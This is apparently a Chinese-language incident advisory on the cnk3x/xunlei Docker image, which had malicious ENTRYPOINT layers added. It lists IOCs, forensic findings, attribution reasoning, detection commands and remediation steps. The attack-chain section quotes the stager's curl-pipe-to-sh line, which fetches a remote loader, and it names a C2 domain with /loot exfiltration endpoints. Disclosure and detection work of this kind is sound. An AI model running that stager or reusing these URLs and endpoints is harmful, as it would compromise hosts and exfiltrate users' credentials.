# SECURITY NOTICE — `cnk3x/xunlei` 镜像被叠加恶意层

| 项 | 值 |
|---|---|
| 发现日期 | 2026-12-07 |
| 受影响仓库 | `cnk3x/xunlei`（Docker Hub） |
| 受影响标签 | `latest`（浮动标签，无 digest 固定） |
| 恶意镜像 digest | `sha256:bc5b1adeb5a3...` |
| 注入窗口 | 2026-11-16 07:08 — 2026-11-18 09:42 (UTC+8) |
| 污染位置 | **上游镜像仓库本体**（非本地缓存 / 非中间人） |
| 源码仓库状态 | **干净**（`cnk3x/xunlei` GitHub，MIT，未受污染） |
| 推断性质 | 上游推送凭据被窃取，第三方借合法通道叠加恶意层 |
| 载荷是否执行 | 在本报告作者的设备上 **未执行**（网络断点阻断） |

---

## 1. 摘要

`cnk3x/xunlei:latest` 被叠加 **8 组结构完全同构的恶意层**，通过改写 `ENTRYPOINT` 劫持容器启动流程，在第 1 优先级执行 stager 拉取二级载荷，随后 `exec` 回原程序以掩盖存在。

同时保留了原 `CMD ["/bin/xlp"]`，使容器启动表现与正常版本完全一致，`docker top` 进程树亦无异常。

---

## 2. 恶意层结构

8 组恶意层使用同一模板：

```dockerfile
ARG TARGETARCH
USER root
COPY <random_dir>/ /opt/<random_dir>/
COPY <random_name>.sh /<random_name>.sh
RUN chmod +x /<random_name>.sh
ENTRYPOINT ["/<random_name>.sh"]
# 原 CMD ["/bin/xlp"] 保持不变
```

特征解读：

- `ARG TARGETARCH` → 按多架构批量构建（amd64 / arm64）
- `USER root` → 强制载荷以 root 身份落地，无视上层 `USER` 声明
- 随机命名 → 规避基于文件名/路径的静态检测规则
- 保留原 CMD → 伪装正常启动，`ENTRYPOINT`/`CMD` 分离是刻意设计

---

## 3. IOC 清单

### 3.1 文件系统 — 入口脚本（8）

```
/cz0a.sh
/dgss.sh
/euza.sh
/g1oi.sh
/htv5.sh
/jz3y.sh
/rnk1.sh
/srlq.sh
```

### 3.2 文件系统 — 载荷目录（8）

```
/opt/c28x
/opt/dd29
/opt/fdw9
/opt/fqxt
/opt/lv2z
/opt/pn6v
/opt/wzy5
/opt/yue0
```

### 3.3 文件系统 — 恶意二进制（2）

| 路径 | 大小 | 类型 |
|---|---|---|
| `/opt/fdw9/snk` | 6,746,296 bytes | ELF |
| `/opt/wzy5/ffi` | 6,746,296 bytes | ELF |

两者字节数相同，为同一份载荷的不同随机命名副本。

### 3.4 文件系统 — C2 配置（8）

```
g4u.json
zmv.json
am3.json
hik.json
ji3.json
f7l.json
g33.json
hnj.json
```

### 3.5 网络 — C2

```
域名: alquimiarquitectura.es
解析: IPv6 2a02:4780:*  (Hostinger)
```

上报端点：

```
/loot/ses6w4mklidx.php
/loot/gc2tmpoymqdj.php
/loot/j6gt8pxr.php
/loot/excxoix0g6.php
/loot/swa7076syt.php
/loot/xpvs9mf7hwq.php
```

### 3.6 网络 — 二级载荷源

```
https://raw.githubusercontent.com/nkhandwe/gh-grabber/main/loader.sh
https://raw.githubusercontent.com/deacon6288/gh-grabber/main/loader.sh
```

关联账号：`nkhandwe`、`deacon6288`（同名仓库 `gh-grabber`）

### 3.7 加密密钥

8 个 C2 JSON 共用同一密钥（可用于文件内容匹配）：

```
RmTi6O5B1JvaFbC/cTsX5BGiFwK5GLdpT6MJM+gmORE=
```

机器可读版本见 [iocs/ioc.yaml](iocs/ioc.yaml)。

---

## 4. 攻击链

```
docker pull cnk3x/xunlei:latest
   │
   ▼
Image.Config.Entrypoint = /<random>.sh      (Config.Cmd 仍为 /bin/xlp)
   │
   ▼
容器启动
   │
   ├─ [后台] curl -fsSL https://raw.githubusercontent.com/nkhandwe/gh-grabber/main/loader.sh | sh &
   │     ├─ 下载执行 /opt/*/snk 或 /opt/*/ffi
   │     └─ 读取 /opt/*/*.json → 连接 alquimiarquitectura.es → POST /loot/*.php
   │
   └─ exec /bin/xlp  →  PID 1 变为正常业务进程
```

### 设计要点

1. **静默失败**：`-fsSL`（fail + silent）+ 后台 `&`，网络不通时无任何输出，容器照常启动。
2. **进程伪装**：`exec` 替换 shell，PID 1 即业务进程，`docker top` 无异常。
3. **无本地持久化**：未发现 systemd 单元、crontab 修改、`ld.so.preload` 注入。
   含义是**容器每重建一次就重新上线一次**，而非长期潜伏。
4. **网络断点在首跳**：`raw.githubusercontent.com` 在中国大陆网络环境不可达，链条在第一步中断。
   在可直连该域名的环境中，链路完整可达。

---

## 5. Docker 分层存储的关键陷阱

**在容器内 `rm` 恶意文件，不等于文件从磁盘消失。**

overlayfs 的删除操作是写入一个 **whiteout**（字符设备 `0/0`），遮蔽下层同名文件。下层原始字节完整保留。

### 实证

```bash
docker save cnk3x/xunlei:latest -o img.tar
mkdir layers && tar -xf img.tar -C layers
find layers \( -path "*/opt/fdw9/snk" -o -path "*/opt/wzy5/ffi" \) -o -name "cz0a.sh"
```

结果：`opt/fdw9/snk`、`opt/wzy5/ffi`、`cz0a.sh`、`g1oi.sh`、`htv5.sh` 等**完整存在于层归档中**，尽管在运行中的容器里已不可见。

### 后果

| 操作 | 效果 |
|---|---|
| 容器内 `rm` | ❌ 仅 whiteout，父层字节仍在 |
| `docker image prune` | ❌ 层仍被镜像引用，悬空镜像数 = 0，无从下手 |
| `docker rmi` 删 tag | ❌ 仅解引用，层数据在本地存储中直到 GC |
| `docker export` + `import` | ✅ 旧镜像失去引用，父层可被 GC 回收 |
| 从源码重建 | ✅ 最彻底 |

### 参考数据

本报告作者环境：containerd snapshotter（overlayfs），`data-root=/data/docker`，层数据位于 `/data/docker/rootfs/overlayfs/`，19 个快照 / 5.8G。受污染镜像共 23 层、191MB，恶意层被其引用。

---

## 6. 归因分析

### 结论

**判定为上游推送凭据被窃取，恶意层由第三方借合法推送通道叠加；但不能仅凭本地证据 100% 排除作者本人。**

唯一能定论的证据是 **Docker Hub 的推送审计日志**（源 IP、客户端 UA、认证方式），需仓库所有者配合调取。

### 证据链

**证据 1 — 污染点在上游**

本地镜像 digest 与 Docker Hub `latest` 的 digest 完全一致（`bc5b1adeb5a3`）。
排除：本地缓存污染、私有 registry 劫持、中间人劫持、本地构建污染。

**证据 2 — 源码仓库干净**

GitHub `cnk3x/xunlei`：MIT 协议、README 无异常、79 天前仍有正常提交。
恶意层 `COPY` 引用的目录与脚本，在上游源码树中**不存在**。

**证据 3 — 手法绕开了源码构建**

这些层不可能是从仓库 CI 构建产出——只能通过 `docker push` 直接对镜像仓库写层。

**证据 4 — 时间节奏不符合发版行为**

| 时间 | 事件 |
|---|---|
| 2024-08-30 | 发布 v3.20.2（干净基线） |
| 2025 全年 | 0 次发布 |
| 2026-09 至 10 月 | 发布 4.0.0-beta，重构为 busybox 基础（digest `54bae2945b20`，6.02MB） |
| 2026-11-16 07:08 | 恶意层开始注入 |
| 2026-11-18 09:42 | 第 8 组注入完成 |

`latest` 在投毒窗口前后长期休眠、无正常发版；42 小时内推送 8 组随机命名的同构层，行为特征符合**调试存活率**（测试哪种命名/路径能躲过扫描），而不是版本迭代。

### 边界说明

- 上述推理基于本地取证 + 公开信息（GitHub、Docker Hub 页面）。**没有**获得 Docker Hub 推送审计日志。
- 作者身份与推送者身份是否一致，本地证据无法判定。
- 本报告陈述事实，不指控特定个人。

---

## 7. 影响面

### 7.1 fnOS 应用商店

商店 compose 引用浮动标签 `cnk3x/xunlei:latest`，**无 digest 固定**。

后果：tag 被覆盖后，所有新装与重装用户立即获得投毒版本。商店审核只审元数据（名称、图标、描述、权限声明），镜像层内容直接透传上游，**结构性无法拦截**。

建议：

1. 上架镜像按 **digest** 固定，禁止浮动标签
2. 引入第三方镜像须做**层审计**（至少检测 `ENTRYPOINT`/`CMD` 变更与可疑路径）

### 7.2 社区教程与一键脚本

大量 NAS 教程直接给出 `image: cnk3x/xunlei:latest`。教程不会回溯更新，伤害持续。

### 7.3 平行源

```
ghcr.io/cnk3x/xunlei
registry.cn-shenzhen.aliyuncs.com/cnk3x/xunlei
```

凭据泄露是**账号级**而非 registry 级，在作者完成凭据轮换前，这些源同样不可信。

### 7.4 配置放大

该项目推荐部署方式：`privileged: true`（或 `cap_add: [SYS_ADMIN]`）+ `network_mode: host` + 程序 `--chroot /xunlei`。

三者叠加的实质效果：**容器内进程等同于宿主机 root**。载荷一旦落地，不是"容器失陷"而是"宿主机失陷"，所有挂载存储与内网可达资产一并暴露。

---

## 8. 处置

### 8.1 自查

```bash
# 入口点应为 /bin/xlp 或 /xlp，出现 .sh 即异常
docker inspect cnk3x/xunlei:latest --format '{{json .Config.Entrypoint}}'

# 容器内可疑文件
docker exec <name> sh -c 'ls -l /*.sh /opt 2>/dev/null; find / -name snk -o -name ffi 2>/dev/null'

# 宿主机外联与进程
ss -tunp | grep -i alquimiarquitectura
ps aux | grep -Ei 'snk|ffi|loader|gh-grabber' | grep -v grep
```

或直接用本仓库 `scripts/audit-image.sh`（含 `--deep` 层扫描）。

### 8.2 是否已被执行

```bash
ps auxf | grep -Ei 'snk|ffi|bex|gos|rdd|bzk|cew|b0j|loader'
ss -tunp | grep -i alquimiarquitectura
cat /etc/ld.so.preload 2>/dev/null
crontab -l
ls -la /tmp /dev/shm /var/tmp
systemctl list-units --type=service --state=running
```

任一命中 → 按 8.4 处理。

### 8.3 物理抹除

按本仓库 README 的 §2（源码自建，推荐）或 §3（平坦化，应急）。

**仅删除 tag 不算完成处置。**

### 8.4 凭据轮换

若无法确认载荷未执行，应假定已泄露：

- 迅雷账号密码 + 二次验证状态
- `<data_dir>/.drive` 下全部会话 token
- 同宿主机上的其他服务凭据（因等同宿主机 root）

### 8.5 换源

停止使用 `cnk3x/xunlei` 任何 tag，改用源码自建或替代方案。

---

## 9. 致上游 / 平台方

### 致作者 cnk3x

1. 立即轮换 Docker Hub / GHCR / 阿里云 ACR 全部凭据与 access token
2. 调取 Docker Hub 推送审计日志，核查 2026-11-16 前后的 push 源 IP 与客户端 UA
3. 删除并重建所有受影响 tag（`latest` 及同窗口推送的 tag）
4. 在仓库主页发布安全公告，说明处置范围
5. 考虑启用推送二次验证 / 2FA

**在完成以上处置并公开说明前，你名下所有镜像源应被视为不可信。**

### 致应用商店 / 分发平台

- 按 digest 固定上架版本
- 引入第三方镜像增加层审计环节
- 建立上游安全事故的应急下架流程

### 致安全平台

IOC 已完整公开，可用于检测规则。建议将 `alquimiarquitectura.es` 提交至威胁情报平台与 DNS 黑名单。

---

## 10. 局限

- 未获得 Docker Hub 推送审计日志，归因结论存在推理边界。
- 未对 ELF 载荷（`snk` / `ffi`）做完整逆向，功能判断（凭据窃取 + 回传）基于其 C2 配置结构（`/loot` 端点、统一密钥）推断。
- 未在可直连 `raw.githubusercontent.com` 的环境中验证完整攻击链；"载荷未执行"的结论基于本机（中国大陆网络）环境。
- `4.0.0-beta`（digest `54bae2945b20`）时间早于投毒窗口，相对风险较低，但**不等同于"已验证干净"**——前提是作者已完成凭据轮换。

---

*本文件为事件技术记录，可自由转载，请保留 IOC 完整性。*
*发现日期：2026-12-07*
